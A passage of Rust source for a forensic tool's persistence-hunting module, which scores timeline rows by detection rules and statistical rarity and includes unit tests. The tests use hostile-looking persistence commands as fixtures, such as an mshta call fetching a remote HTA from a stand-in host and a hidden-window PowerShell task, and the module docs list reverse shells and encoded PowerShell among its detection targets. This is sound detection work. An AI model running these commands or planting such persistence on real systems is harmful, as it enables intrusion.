//! Hunting: every timeline row gets masstin's analysis tail, `hunt`,
//! `hunt_score` and `hunt_why` (`verdict` and `notes` stay the analyst's).
//!
//! Two engines look at each row:
//!
//! * **knowledge** ([`rules`]) — what known-bad persistence looks like
//!   (LOLBins with URLs, encoded PowerShell, `ld.so.preload`, reverse
//!   shells, scratch folders, system names outside their folders…), and
//!   what a stock system ships with ([`known_good`]), plus the analyst's
//!   own clean CSVs (`--known-good`);
//! * **statistics** ([`rarity`]) — how unusual the row is compared with the
//!   rows of the same technique in this run: on how many hosts it appears,
//!   how common its folder and its name shape are, whether it was written
//!   in a burst with other techniques. Calibrated against the run's own
//!   rows, Benjamini-Hochberg across the run; the only chosen number is
//!   `--alpha`.
//!
//! `--baseline <date>`: rows written before it are the reference (what the
//! machine looked like when it was trusted); rows after it are the ones put
//! to the test, and are `candidate` when nothing else is said about them.
//!
//! `hunt` takes the six words masstin, caarea, faramir and allymacb share
//! (masstin's `docs/csv-format.md`, "The same tail in caarea, faramir and
//! allymacb"): `significant`, `candidate`, `habitual`, `baseline`,
//! `not_evaluated`, or empty with `--no-hunt`. The state comes from the
//! strongest evidence: a high rule gives `significant`, a medium rule
//! `candidate`, a low rule leaves the statistical state as it is; when a test
//! and a rule both speak, the stronger state wins. `hunt_why` says which
//! spoke: a rule's clause starts with `rule <id> (<level>): `, the test's
//! clause is in words. `suspicious` is the analyst's word, in `verdict`.

pub mod explain;
pub mod known_good;
pub mod marks;
pub mod measured;
pub mod normalize;
pub mod rarity;
pub mod rules;
pub mod stats;

use std::path::PathBuf;

use chrono::{NaiveDate, NaiveDateTime};

use crate::errors::FaramirError;
use crate::event::Event;
use crate::windows::diag;

pub use known_good::KnownGood;
pub use marks::{Left, Marks};
pub use normalize::{normalize, Row, State};
pub use rules::{Level, Rule, RULES};

/// The `hunt` column: the words of the tail the tools share, and no others
/// (`significant`, `candidate`, `habitual`, `baseline`, `not_evaluated`, or
/// empty with hunting off). The highest wins when several apply.
pub use huntscale::Hunt;
/// `-10 · log10` of a probability, 0 to 100: what a test contributes to
/// `hunt_score` (its p-value against the reference rows, never its q-value).
pub use huntscale::score::points_of as rarity_points;

/// Default false-discovery rate.
pub const DEFAULT_ALPHA: f64 = 0.05;

/// The hunt's verdict on one row: the three columns it writes.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Verdict {
    pub hunt: Hunt,
    /// `hunt_score`, 0–100: masstin's rarity, with the rules' evidence added
    /// in the same unit (see [`score_for`]).
    pub score: u8,
    /// q-value when the row was tested; 1 when habitual; None otherwise.
    pub q: Option<f64>,
    pub reasons: Vec<String>,
}

impl Verdict {
    /// The `hunt_score` column: empty only when the hunt was off.
    pub fn hunt_score(&self) -> String {
        if self.hunt == Hunt::None {
            String::new()
        } else {
            self.score.to_string()
        }
    }

    /// The `hunt_why` column: the rules first (`rule <id> (<level>): …`,
    /// strongest first), then the test and the rest in words, `; ` between.
    pub fn hunt_why(&self) -> String {
        self.reasons.join("; ")
    }
}

/// The evidence a row carries, for the score.
#[derive(Debug, Clone, Copy, Default)]
pub struct Evidence {
    /// Rule points: the measured rarity of every rule that counts on the
    /// row's system ([`measured::points`]), summed.
    pub rule_points: u32,
    pub tested: bool,
    /// The test's p-value: the share of the technique's reference rows
    /// that are at least as unusual (add-one corrected). The rarity of the
    /// row, in the sense a rule's points are: the share of normal rows
    /// that show at least this.
    pub p: f64,
}

/// `hunt_score`, the definition of the four tools: −10·log10 of how rare
/// the row is, rounded, 0 to 100. Every contribution is the same quantity,
/// the share of normal rows that show at least this:
///
/// * the statistical test gives it measured on the run: its p-value, the
///   share of the technique's reference rows at least as unusual. Not its
///   q-value: that one is corrected for every row put to the test and
///   decides `significant`; it is not a rarity, and a score made of it sat
///   an order of magnitude below a rule that says the same thing;
/// * every rule that fired gives it measured on clean rows of the row's
///   system ([`measured`]); rules add, as independent evidence does in
///   log space.
///
/// The test and the rules of a row are NOT added: a test that finds the
/// folder or the name of an entry rare and a rule that fires on that
/// folder or that name read the same fact twice. The row takes the
/// stronger of the two, which holds whatever their dependence. A reference
/// row (`habitual`, `baseline`) is 0: p = 1, not judged.
///
/// Read as masstin reads it: 0 no rarer than chance, 13 one in twenty (the
/// default alpha), 20 one in a hundred, 29 a rule that never fired on the
/// reference (the bound 750 rows give), 30 one in a thousand, 60 one in a
/// million, 100 the cap.
pub fn score_for(hunt: Hunt, e: &Evidence) -> u8 {
    match hunt {
        Hunt::Habitual | Hunt::Baseline | Hunt::None => 0,
        _ => {
            let stat = if e.tested { rarity_points(e.p) } else { 0.0 };
            stat.max(e.rule_points as f64).round().clamp(0.0, 100.0) as u8
        }
    }
}

/// A p or a q as `hunt_why` writes it: three decimals, and below one in a
/// thousand its two leading digits (`4.16e-4`), since the score is read from
/// it again (`--why`) and `0.000` would say nothing.
pub fn share_text(p: f64) -> String {
    if p > 0.0 && p < 0.001 {
        format!("{p:.2e}")
    } else {
        format!("{p:.3}")
    }
}

#[derive(Debug, Clone)]
pub struct HuntSettings {
    pub enabled: bool,
    pub baseline: Option<NaiveDateTime>,
    pub alpha: f64,
    pub known_good: Vec<PathBuf>,
    /// What this run is told about a rule, by id: turned off, or given another level.
    pub rules: std::collections::BTreeMap<String, RuleSetting>,
}

/// What a run is told about one rule of the catalogue. Its points are not
/// among what can be told: they are measured on clean machines, and a number
/// typed in would stop meaning "one clean row in so many".
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum RuleSetting {
    /// The rule is not run: it gives no clause, no points and no state.
    Off,
    /// The rule gives the state of this level (`high`: significant, `medium`: candidate, `low`: none by itself).
    Level(Level),
}

impl RuleSetting {
    pub fn label(self) -> &'static str {
        match self {
            RuleSetting::Off => "off",
            RuleSetting::Level(l) => l.label(),
        }
    }
}

/// `H1002=off`, `H1027=high`, `H3013=default`: the rule and what it is set to
/// (`None` for `default`, the level of the catalogue). The id in any case.
pub fn parse_rule_setting(text: &str) -> Result<(String, Option<RuleSetting>), FaramirError> {
    let invalid = |why: &str| FaramirError::HuntRuleInvalid(format!("{text}: {why}. Write it as H1002=off, H1027=high, H3013=default; --rules lists every rule"));
    let (id, value) = text.split_once('=').ok_or_else(|| invalid("a rule and what to set it to, with = between"))?;
    let id = id.trim().to_uppercase();
    if rules::by_id(&id).is_none() {
        return Err(invalid("no rule has that id"));
    }
    let setting = match value.trim().to_lowercase().as_str() {
        "off" => Some(RuleSetting::Off),
        "low" => Some(RuleSetting::Level(Level::Low)),
        "medium" => Some(RuleSetting::Level(Level::Medium)),
        "high" => Some(RuleSetting::Level(Level::High)),
        "default" => None,
        _ => return Err(invalid("the setting is one of off, low, medium, high, default")),
    };
    // (the level the catalogue already gives is not a setting)
    let same = matches!(setting, Some(RuleSetting::Level(l)) if rules::by_id(&id).is_some_and(|r| r.level == l));
    Ok((id, if same { None } else { setting }))
}

/// The settings of a case (`id` to `off`, `low`, `medium`, `high`) as the hunt takes them; what is not understood is left out.
pub fn rule_settings(kept: &std::collections::BTreeMap<String, String>) -> std::collections::BTreeMap<String, RuleSetting> {
    kept.iter().filter_map(|(id, value)| parse_rule_setting(&format!("{id}={value}")).ok().and_then(|(id, s)| s.map(|s| (id, s)))).collect()
}

impl Default for HuntSettings {
    fn default() -> Self {
        HuntSettings { enabled: true, baseline: None, alpha: DEFAULT_ALPHA, known_good: Vec::new(), rules: Default::default() }
    }
}

#[derive(Debug, Default, Clone)]
pub struct HuntReport {
    pub rows: usize,
    /// Rows made `significant` by a high rule.
    pub rule_high: usize,
    /// Rows made `candidate` by a medium rule.
    pub rule_medium: usize,
    pub significant: usize,
    pub candidate: usize,
    pub habitual: usize,
    pub baseline: usize,
    pub not_evaluated: usize,
    pub clean: usize,
    pub stock: usize,
    /// Rows the clean reference hosts carry.
    pub reference: usize,
    pub known_good: usize,
    pub after_baseline: usize,
    pub hosts: usize,
    pub tested: usize,
    /// Tested rows with q at or below alpha.
    pub passed: usize,
    pub no_reference: Vec<String>,
    pub mode_windows: Option<rarity::Mode>,
    pub mode_linux: Option<rarity::Mode>,
}

impl HuntReport {
    /// One line for the console and the diagnostics.
    pub fn summary_line(&self) -> String {
        format!(
            "{} row(s): {} significant ({} by a high rule), {} candidate ({} by a medium rule), {} habitual, {} baseline, {} not evaluated; {} stock, {} on the clean reference, {} known-good; {} host(s), {} tested statistically, {} at or below alpha",
            self.rows,
            self.significant,
            self.rule_high,
            self.candidate,
            self.rule_medium,
            self.habitual,
            self.baseline,
            self.not_evaluated,
            self.stock,
            self.reference,
            self.known_good,
            self.hosts,
            self.tested,
            self.passed
        )
    }
}

/// `YYYY-MM-DD`, `YYYY-MM-DD HH:MM`, `YYYY-MM-DD HH:MM:SS` or ISO `T` forms.
pub fn parse_baseline(s: &str) -> Result<NaiveDateTime, FaramirError> {
    let t = s.trim();
    for f in ["%Y-%m-%d %H:%M:%S", "%Y-%m-%dT%H:%M:%S", "%Y-%m-%d %H:%M", "%Y-%m-%dT%H:%M"] {
        if let Ok(dt) = NaiveDateTime::parse_from_str(t.trim_end_matches('Z'), f) {
            return Ok(dt);
        }
    }
    if let Ok(d) = NaiveDate::parse_from_str(t, "%Y-%m-%d") {
        return d.and_hms_opt(0, 0, 0).ok_or_else(|| FaramirError::HuntBaselineInvalid(s.to_string()));
    }
    Err(FaramirError::HuntBaselineInvalid(s.to_string()))
}

pub fn validate_alpha(alpha: f64) -> Result<f64, FaramirError> {
    if alpha.is_finite() && alpha > 0.0 && alpha < 1.0 {
        Ok(alpha)
    } else {
        Err(FaramirError::HuntAlphaInvalid(format!("{alpha}")))
    }
}

/// Evaluate every event. The verdicts line up with `events` by position.
pub fn evaluate(events: &[Event], settings: &HuntSettings) -> (Vec<Verdict>, HuntReport) {
    let mut report = HuntReport { rows: events.len(), ..Default::default() };
    if !settings.enabled {
        diag::record(FaramirError::HuntDisabled("--no-hunt: hunt, hunt_score and hunt_why are left empty".into()));
        return (vec![Verdict::default(); events.len()], report);
    }
    let rows: Vec<Row> = events.iter().enumerate().map(|(i, e)| normalize(i, e)).collect();

    let (kg, kg_errors) = KnownGood::load(&settings.known_good);
    let kg = kg.with_reference();
    for e in kg_errors {
        diag::record(e);
    }

    // timestamps present but not parseable
    let unparsed = events.iter().zip(&rows).filter(|(e, r)| !e.timestamp.trim().is_empty() && r.ts.is_none() && !e.timestamp.starts_with("1970-01-01")).count();
    if unparsed > 0 {
        diag::record(FaramirError::HuntTimestampUnparsed(format!("{unparsed} row(s)")));
    }

    let stock: Vec<Option<&'static str>> = rows.iter().map(known_good::stock_reason).collect();
    let in_kg: Vec<Option<&'static str>> = rows.iter().map(|r| kg.reason(r)).collect();
    let exempt: Vec<bool> = stock.iter().zip(&in_kg).map(|(s, k)| s.is_some() || k.is_some()).collect();
    // vouched for by its folder alone (a service in System32 no clean host and no list knows)
    let by_folder: Vec<bool> = stock.iter().zip(&in_kg).map(|(s, k)| *s == Some(known_good::STOCK_FOLDER) && k.is_none()).collect();
    // what the run was told about the rules: one turned off is not run, one given another level speaks at that level
    let matched: Vec<Vec<&'static Rule>> = rows.iter().map(|row| rules::matching(row).into_iter().filter(|r| settings.rules.get(r.id) != Some(&RuleSetting::Off)).collect()).collect();
    let level_of = |r: &Rule| match settings.rules.get(r.id) {
        Some(RuleSetting::Level(l)) => *l,
        _ => r.level,
    };

    let (stats, rar) = rarity::rarity(&rows, settings.baseline, &exempt, settings.alpha);
    report.hosts = rar.hosts_windows + rar.hosts_linux;
    report.tested = rar.tested;
    report.passed = rar.significant;
    report.no_reference = rar.no_reference.clone();
    report.mode_windows = rar.mode_windows;
    report.mode_linux = rar.mode_linux;
    for (os, hosts, mode) in [("Windows", rar.hosts_windows, rar.mode_windows), ("Linux", rar.hosts_linux, rar.mode_linux)] {
        if hosts == 1 {
            diag::record(FaramirError::HuntSingleHost(match mode {
                Some(rarity::Mode::None) => format!("{os}: no --baseline, the statistical test is skipped (rules and stock lists still apply); give --baseline <date> or several hosts"),
                _ => format!("{os}: fleet prevalence not measured, rows are tested against the rows before the baseline"),
            }));
        }
    }
    if !rar.no_reference.is_empty() {
        diag::record(FaramirError::HuntNoReference(rar.no_reference.join(", ")));
    }

    let mut verdicts = Vec::with_capacity(rows.len());
    for (i, row) in rows.iter().enumerate() {
        let mut reasons: Vec<String> = Vec::new();
        let mut points: u32 = 0;
        // strongest rule first; catalogue order within a level. A rule measured
        // common on this system is noise: its clause stays, it adds no points
        // and does not speak for the state.
        let mut fired = matched[i].clone();
        fired.sort_by_key(|r| std::cmp::Reverse(level_of(r)));
        // A deleted value whose key is not known says only that this text was once
        // in the registry: not in which key, nor when. When what it names is a file
        // of an installed program or of the system (Office writes its registrations
        // again at every update, by the hundred), being gone is no reason to read it:
        // `H3014` keeps its clause and gives neither points nor a state.
        let loose_of_a_program = row.technique == "deleted_registry_persistence"
            && row.location.contains("key unknown")
            && matches!(row.family, huntscale::paths::DirFamily::ProgramFiles | huntscale::paths::DirFamily::System32 | huntscale::paths::DirFamily::SysWow64 | huntscale::paths::DirFamily::WindowsDir | huntscale::paths::DirFamily::Bare);
        let counting: Vec<&'static Rule> = fired.iter().copied().filter(|r| measured::counts(r.id, row.os) && !(loose_of_a_program && r.id == "H3014")).collect();
        let loose_and_quiet = loose_of_a_program && counting.is_empty();
        // an entry a clean host carries, or the analyst's known-good CSV: its
        // rules keep their clause and add nothing
        let clean = in_kg[i].is_some();
        if !clean {
            points = rules::points_of(&counting, |id| measured::points(id, row.os));
        }
        for rule in &fired {
            reasons.push(format!("rule {} ({}): {} [{}]", rule.id, level_of(rule).label(), rule.title, rule.attack));
        }
        let mut ev = Evidence { rule_points: points, ..Default::default() };
        let vouched = exempt[i];
        let st = &stats[i];
        let after_baseline = settings.baseline.is_some_and(|b| row.ts.is_none_or(|t| t >= b)) && row.state == State::Live;
        // the folder of an entry does not vouch for what its command line does:
        // the rules that read the command still speak. (It does vouch for when
        // it was written: a system writes to its own services and tasks at every
        // update, and on the lab hosts that floor alone made 268 stock rows
        // candidates.)
        // What is no longer there is worth a look whatever it is, but for what the
        // system itself makes and deletes all day and nothing else speaks of: the
        // copy of a per-user service, a program of Windows in its own folder.
        let system_folder = matches!(row.family, huntscale::paths::DirFamily::System32 | huntscale::paths::DirFamily::SysWow64 | huntscale::paths::DirFamily::WindowsDir);
        let gone_and_stock = row.state != State::Live && (stock[i] == Some(known_good::PER_USER_SERVICE) || stock[i] == Some(known_good::PACKAGE_LEFTOVER) || (stock[i].is_some() && system_folder)) && counting.iter().all(|r| r.id == "H3014");
        let review_floor = (after_baseline && !vouched) || (row.state != State::Live && !clean && !gone_and_stock && !loose_and_quiet);
        let command_speaks = by_folder[i] && counting.iter().any(|r| level_of(r) == Level::Medium && rules::READS_THE_COMMAND.contains(&r.id));

        // what the statistics (and the row's state) say
        let by_test = if st.significant {
            Hunt::Significant
        } else if review_floor || st.tested {
            Hunt::Candidate
        } else if vouched || st.role == rarity::Role::Shared {
            Hunt::Habitual
        } else if st.role == rarity::Role::Baseline {
            Hunt::Baseline
        } else {
            Hunt::NotEvaluated
        };
        // what the rules say: a high rule is `significant` whatever the stock
        // pattern list says; a medium rule is `candidate` unless the entry is
        // stock; a low rule leaves the test's state alone, and on a row no
        // test judged it gives `candidate`, so a score never comes without a
        // state. An entry the clean reference hosts or the known-good CSV
        // carry is vouched for by identity: no rule changes its state.
        let strongest = counting.first().map(|r| level_of(r));
        let by_rule = match strongest {
            _ if clean => None,
            Some(Level::High) => Some(Hunt::Significant),
            Some(Level::Medium) if !vouched || command_speaks => Some(Hunt::Candidate),
            Some(Level::Low) if !vouched && by_test == Hunt::NotEvaluated => Some(Hunt::Candidate),
            _ => None,
        };
        // the stronger state wins
        let hunt = by_rule.map_or(by_test, |r| r.max(by_test));
        match (strongest, by_rule) {
            (Some(Level::High), Some(Hunt::Significant)) => report.rule_high += 1,
            (Some(Level::Medium), Some(Hunt::Candidate)) => report.rule_medium += 1,
            _ => {}
        }
        let q = if st.tested {
            Some(st.q)
        } else if vouched || st.role == rarity::Role::Shared {
            Some(1.0)
        } else {
            None
        };

        ev.tested = st.tested;
        ev.p = st.p;
        if st.significant {
            let mut detail: Vec<String> = Vec::new();
            if let Some((h, n)) = st.fleet {
                if !st.coords.iter().any(|c| c.name == "fleet") {
                    detail.push(format!("on {h} of {n} hosts"));
                }
            }
            detail.extend(st.unusual().iter().map(|c| format!("{}: {}", c.name, c.detail)));
            reasons.push(format!("rare among {} {} row(s) (p={}, q={}): {}", st.reference, row.technique, share_text(st.p), share_text(st.q), detail.join(", ")));
        } else if st.tested {
            // only mention the strongest unusual coordinate when a rule flagged the row
            if by_rule.is_some() {
                if let Some(c) = st.unusual().first() {
                    reasons.push(format!("{}: {}", c.name, c.detail));
                }
            } else if !review_floor {
                // the test alone made the row a candidate (it is on one host of
                // several) and did not find it rare: said, or the state comes
                // with no reason at all
                if let Some((h, n)) = st.fleet {
                    reasons.push(format!("on {h} of {n} hosts"));
                }
            }
            // its p is in the score whatever else spoke: said always, so the
            // score can be laid out from the row alone (`--why`)
            reasons.push(format!("tested, not rare among {} {} row(s) (p={})", st.reference, row.technique, share_text(st.p)));
        }
        if gone_and_stock {
            reasons.push(row.state.label().to_string());
        }
        // (said too when another rule counts: `H3014` gave no points, and the row says so)
        if loose_and_quiet || (loose_of_a_program && fired.iter().any(|r| r.id == "H3014")) {
            reasons.push(format!("{}, a value of no known key that names a file of an installed program", row.state.label()));
        }
        if review_floor {
            if row.state != State::Live {
                reasons.push(row.state.label().to_string());
            }
            if after_baseline && !vouched {
                reasons.push(match row.ts {
                    Some(_) => "written after the baseline".to_string(),
                    None => "undated".to_string(),
                });
            }
        }
        if after_baseline {
            report.after_baseline += 1;
        }
        if let Some(s) = stock[i] {
            reasons.push(s.to_string());
            report.stock += 1;
        }
        if let Some(why) = in_kg[i] {
            reasons.push(why.to_string());
            if why == known_good::REFERENCE_REASON {
                report.reference += 1;
            } else {
                report.known_good += 1;
            }
        }
        match st.role {
            rarity::Role::Baseline => reasons.push("before the baseline".to_string()),
            rarity::Role::Shared => {
                if let Some((h, n)) = st.fleet {
                    reasons.push(format!("on {h} of {n} hosts"));
                }
            }
            rarity::Role::NotEvaluated if hunt == Hunt::NotEvaluated => {
                let mode = match row.os {
                    normalize::Os::Linux => rar.mode_linux,
                    _ => rar.mode_windows,
                };
                reasons.push(match mode {
                    Some(rarity::Mode::None) => "not evaluated: one host and no baseline".to_string(),
                    _ => format!("not evaluated: no other {} row to compare with", row.technique),
                });
            }
            _ => {}
        }
        match hunt {
            Hunt::Significant => report.significant += 1,
            Hunt::Candidate => report.candidate += 1,
            Hunt::Habitual => report.habitual += 1,
            Hunt::Baseline => report.baseline += 1,
            Hunt::NotEvaluated => report.not_evaluated += 1,
            Hunt::None => report.clean += 1,
        }
        verdicts.push(Verdict { hunt, score: score_for(hunt, &ev), q, reasons });
    }
    if report.after_baseline > 0 {
        diag::record(FaramirError::HuntAfterBaseline(format!("{} row(s)", report.after_baseline)));
    }
    diag::record(FaramirError::HuntSummary(report.summary_line()));
    (verdicts, report)
}

#[cfg(test)]
mod tests {
    use super::*;
    use super::normalize::Os;

    fn ev(host: &str, artifact: &str, cmd: &str, ts: &str) -> Event {
        Event {
            timestamp: ts.into(),
            computer: host.into(),
            artifact: artifact.into(),
            event_id: 0,
            pid: 0,
            subject_username: "System".into(),
            target_username: "System".into(),
            processname: String::new(),
            commandline: Some(cmd.into()),
            source_file: "x".into(),
            ..Default::default()
        }
    }

    #[test]
    fn a_known_good_entry_is_habitual_whatever_its_rules() {
        diag::clear();
        let dir = std::env::temp_dir().join(format!("faramir_kg_{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let csv = dir.join("clean.csv");
        std::fs::write(&csv, "event_type,detail\nwindows:persistence:registry_run_key,\"mshta http://x/a.hta\"\n").unwrap();
        let events = vec![
            ev("H", "windows:persistence:registry_run_key", "mshta http://x/a.hta", "2026-10-28 12:00:00.000"),
            ev("H", "windows:persistence:registry_run_key", "mshta http://y/b.hta", "2026-10-28 12:00:00.000"),
        ];
        let settings = HuntSettings { known_good: vec![csv.clone()], ..HuntSettings::default() };
        let (v, report) = evaluate(&events, &settings);
        assert_eq!(v[0].hunt, Hunt::Habitual, "{:?}", v[0]);
        assert_eq!(v[0].score, 0);
        assert!(v[0].hunt_why().starts_with("rule H") && v[0].hunt_why().ends_with(known_good::CSV_REASON), "{}", v[0].hunt_why());
        assert_eq!(v[1].hunt, Hunt::Significant, "the same high rule on an entry nothing vouches for: {:?}", v[1]);
        assert_eq!(report.known_good, 1);
        assert_eq!(report.rule_high, 1, "the summary counts the row a high rule made significant, not the one that is vouched for");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn baseline_parsing() {
        assert!(parse_baseline("2026-10-01").is_ok());
        assert!(parse_baseline("2026-10-01 13:45").is_ok());
        assert!(parse_baseline("2026-10-01 13:45:10").is_ok());
        assert!(parse_baseline("2026-10-01T13:45:10Z").is_ok());
        assert_eq!(parse_baseline("01/10/2026").unwrap_err().error_number(), 7001);
        assert_eq!(parse_baseline("").unwrap_err().error_number(), 7001);
        assert_eq!(validate_alpha(0.0).unwrap_err().error_number(), 7002);
        assert_eq!(validate_alpha(1.0).unwrap_err().error_number(), 7002);
        assert_eq!(validate_alpha(f64::NAN).unwrap_err().error_number(), 7002);
        assert!(validate_alpha(0.05).is_ok());
    }

    #[test]
    fn hunt_states_order_and_labels() {
        assert_eq!(Hunt::ALL.len(), 6, "the six words of the shared tail, no others");
        assert!(Hunt::Significant > Hunt::Candidate);
        assert!(Hunt::Candidate > Hunt::Habitual);
        assert!(Hunt::Habitual > Hunt::Baseline);
        assert!(Hunt::Baseline > Hunt::NotEvaluated);
        assert!(Hunt::NotEvaluated > Hunt::None);
        assert_eq!(Hunt::parse("SIGNIFICANT"), Some(Hunt::Significant));
        assert_eq!(Hunt::parse(""), Some(Hunt::None));
        assert_eq!(Hunt::parse("not_evaluated"), Some(Hunt::NotEvaluated));
        assert_eq!(Hunt::parse("weird"), None);
        for w in ["review", "malicious", "suspicious", "alert", "anomalous"] {
            assert_eq!(Hunt::parse(w), None, "{w} is not a word of the shared tail");
        }
        for h in Hunt::ALL {
            assert_eq!(Hunt::parse(h.label()), Some(h));
        }
        // masstin's words, spelled the same
        for w in ["significant", "candidate", "habitual", "not_evaluated", "baseline"] {
            assert!(Hunt::parse(w).is_some(), "{w}");
        }
    }

    #[test]
    fn hunt_score_and_hunt_why_text() {
        let v = Verdict { hunt: Hunt::Significant, score: 42, q: Some(0.012345), reasons: vec!["rare".into(), "x".into()] };
        assert_eq!(v.hunt_score(), "42");
        assert_eq!(v.hunt_why(), "rare; x");
        let v = Verdict { hunt: Hunt::Habitual, score: 0, q: Some(1.0), reasons: vec!["stock Linux entry".into()] };
        assert_eq!(v.hunt_score(), "0");
        assert_eq!(v.hunt_why(), "stock Linux entry");
        assert_eq!(Verdict::default().hunt_score(), "", "hunt off");
        assert_eq!(Verdict::default().hunt_why(), "");
    }

    #[test]
    fn rarity_points_are_masstins_decibans() {
        assert_eq!(rarity_points(1.0), 0.0);
        assert_eq!(rarity_points(2.0), 0.0);
        assert!((rarity_points(0.05) - 13.01).abs() < 0.01);
        assert!((rarity_points(0.01) - 20.0).abs() < 1e-9);
        assert!((rarity_points(0.001) - 30.0).abs() < 1e-9);
        assert!((rarity_points(1e-6) - 60.0).abs() < 1e-9);
        assert_eq!(rarity_points(1e-12), 100.0);
        assert_eq!(rarity_points(0.0), 100.0);
        assert_eq!(rarity_points(f64::NAN), 0.0);
    }

    #[test]
    fn score_is_masstins_rarity_plus_the_rules() {
        let e = |rule_points, tested, p| Evidence { rule_points, tested, p };
        // the statistics alone: the rarity the test measured
        assert_eq!(score_for(Hunt::Significant, &e(0, true, 0.05)), 13);
        assert_eq!(score_for(Hunt::Significant, &e(0, true, 0.001)), 30);
        assert_eq!(score_for(Hunt::Significant, &e(0, true, 1e-6)), 60);
        assert_eq!(score_for(Hunt::Significant, &e(0, true, 1e-12)), 100);
        assert_eq!(score_for(Hunt::Candidate, &e(0, true, 0.2)), 7);
        assert_eq!(score_for(Hunt::Candidate, &e(0, true, 1.0)), 0);
        assert_eq!(score_for(Hunt::Candidate, &e(0, false, 1.0)), 0, "deleted, nothing else: nothing to say in numbers");
        // the rules alone: their measured points, whatever the level
        assert_eq!(score_for(Hunt::Significant, &e(29, false, 1.0)), 29);
        assert_eq!(score_for(Hunt::Candidate, &e(24, false, 1.0)), 24);
        assert_eq!(score_for(Hunt::Candidate, &e(10, false, 1.0)), 10);
        assert_eq!(score_for(Hunt::NotEvaluated, &e(10, false, 1.0)), 10);
        // rules add among themselves and cap at 100; the test and the rules
        // do not add: the stronger of the two
        assert_eq!(score_for(Hunt::Significant, &e(90, true, 0.05)), 90);
        assert_eq!(score_for(Hunt::Significant, &e(90 + 20 + 10, false, 1.0)), 100);
        assert_eq!(score_for(Hunt::Candidate, &e(20 + 10, true, 0.1)), 30);
        assert_eq!(score_for(Hunt::Significant, &e(10, true, 0.01)), 20);
        assert_eq!(score_for(Hunt::Significant, &e(33, true, 0.001)), 33);
        assert_eq!(score_for(Hunt::Significant, &e(21, true, 0.0005)), 33);
        // reference rows are 0 whatever fired
        for h in [Hunt::Habitual, Hunt::Baseline, Hunt::None] {
            assert_eq!(score_for(h, &e(90, true, 0.001)), 0, "{h:?}");
        }
        // a rule's points survive a test that finds nothing
        assert_eq!(score_for(Hunt::Significant, &e(29, true, 1.0)), 29);
        assert_eq!(score_for(Hunt::Candidate, &e(24, true, 1.0)), 24);
    }

    #[test]
    fn a_deleted_value_of_no_known_key_is_read_for_what_it_runs_not_for_being_gone() {
        diag::clear();
        let loose = |cmd: &str| Event { source_file: "SOFTWARE:deleted value (Default) (key unknown)".into(), ..ev("H", "windows:persistence:deleted:deleted_registry_persistence", cmd, "") };
        let events = vec![
            loose("\"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\" \"%1\""),
            loose("ole32.dll"),
            loose("C:\\Users\\Public\\upd.exe"),
            loose("C:\\Users\\bob\\AppData\\Roaming\\x\\x.exe"),
            // the same program in a key that is known: gone, and worth a look
            ev("H", "windows:persistence:deleted:registry_run_key", "\"C:\\Program Files\\Vendor\\gone.exe\"", ""),
        ];
        let (v, _) = evaluate(&events, &HuntSettings::default());
        for quiet in [&v[0], &v[1]] {
            assert_eq!((quiet.hunt, quiet.score), (Hunt::NotEvaluated, 0), "{quiet:?}");
            assert!(quiet.hunt_why().contains("a value of no known key that names a file of an installed program"), "{quiet:?}");
        }
        assert_eq!(v[2].hunt, Hunt::Significant, "a scratch folder speaks whatever the key was: {:?}", v[2]);
        assert_eq!(v[3].hunt, Hunt::Candidate, "{:?}", v[3]);
        assert_eq!(v[4].hunt, Hunt::Candidate, "{:?}", v[4]);
    }

    #[test]
    fn a_rule_is_turned_off_or_given_another_level_for_a_run() {
        diag::clear();
        let events = vec![
            ev("H", "windows:persistence:scheduled_task", "powershell.exe -WindowStyle Hidden -File D:\\jobs\\backup.ps1", "2026-10-28 12:00:00.000"),
            ev("H", "windows:persistence:registry_run_key", "mshta http://x/a.hta", "2026-10-28 12:00:00.000"),
        ];
        let (v, _) = evaluate(&events, &HuntSettings::default());
        assert_eq!((v[0].hunt, v[0].score), (Hunt::Candidate, 66), "two medium rules that read different facts: {:?}", v[0]);
        assert_eq!(v[1].hunt, Hunt::Significant);
        // one of the two off: its clause, its points and its say are gone
        let set = |pairs: &[&str]| HuntSettings { rules: pairs.iter().map(|p| parse_rule_setting(p).unwrap()).filter_map(|(id, s)| s.map(|s| (id, s))).collect(), ..Default::default() };
        let (v, _) = evaluate(&events, &set(&["H1002=off"]));
        assert_eq!((v[0].hunt, v[0].score), (Hunt::Candidate, 33), "{:?}", v[0]);
        assert!(!v[0].hunt_why().contains("H1002") && v[0].hunt_why().contains("rule H1027 (medium)"), "{}", v[0].hunt_why());
        // the other made high: the state follows the level, the points stay what was measured
        let (v, _) = evaluate(&events, &set(&["h1027=high"]));
        assert_eq!((v[0].hunt, v[0].score), (Hunt::Significant, 66), "{:?}", v[0]);
        assert!(v[0].hunt_why().starts_with("rule H1027 (high): "), "the strongest first: {}", v[0].hunt_why());
        // made low, a rule gives no state by its level: a row nothing else judged is still a candidate
        let (v, _) = evaluate(&events, &set(&["H1027=low", "H1002=low"]));
        assert_eq!(v[0].hunt, Hunt::Candidate, "{:?}", v[0]);
        assert!(v[0].hunt_why().contains("rule H1027 (low)") && v[0].hunt_why().contains("rule H1002 (low)"), "{}", v[0].hunt_why());
        // both rules of the first row off: nothing speaks of it
        let (v, _) = evaluate(&events, &set(&["H1002=off", "H1027=off"]));
        assert_eq!((v[0].hunt, v[0].score), (Hunt::NotEvaluated, 0), "{:?}", v[0]);
    }

    #[test]
    fn a_rule_setting_is_a_rule_of_the_catalogue_and_a_level() {
        assert_eq!(parse_rule_setting("H1002=off").unwrap(), ("H1002".to_string(), Some(RuleSetting::Off)));
        assert_eq!(parse_rule_setting(" h1027 = High ").unwrap(), ("H1027".to_string(), Some(RuleSetting::Level(Level::High))));
        assert_eq!(parse_rule_setting("H1027=default").unwrap().1, None);
        assert_eq!(parse_rule_setting("H1027=medium").unwrap().1, None, "the level it already has is not a setting");
        for bad in ["H9999=off", "H1002", "H1002=loud", "=off", ""] {
            let e = parse_rule_setting(bad).unwrap_err();
            assert_eq!((e.code(), e.error_number()), ("ERR_HUNT_RULE_INVALID", 7015), "{bad}");
            assert!(e.to_string().contains("--rules lists every rule"), "{e}");
        }
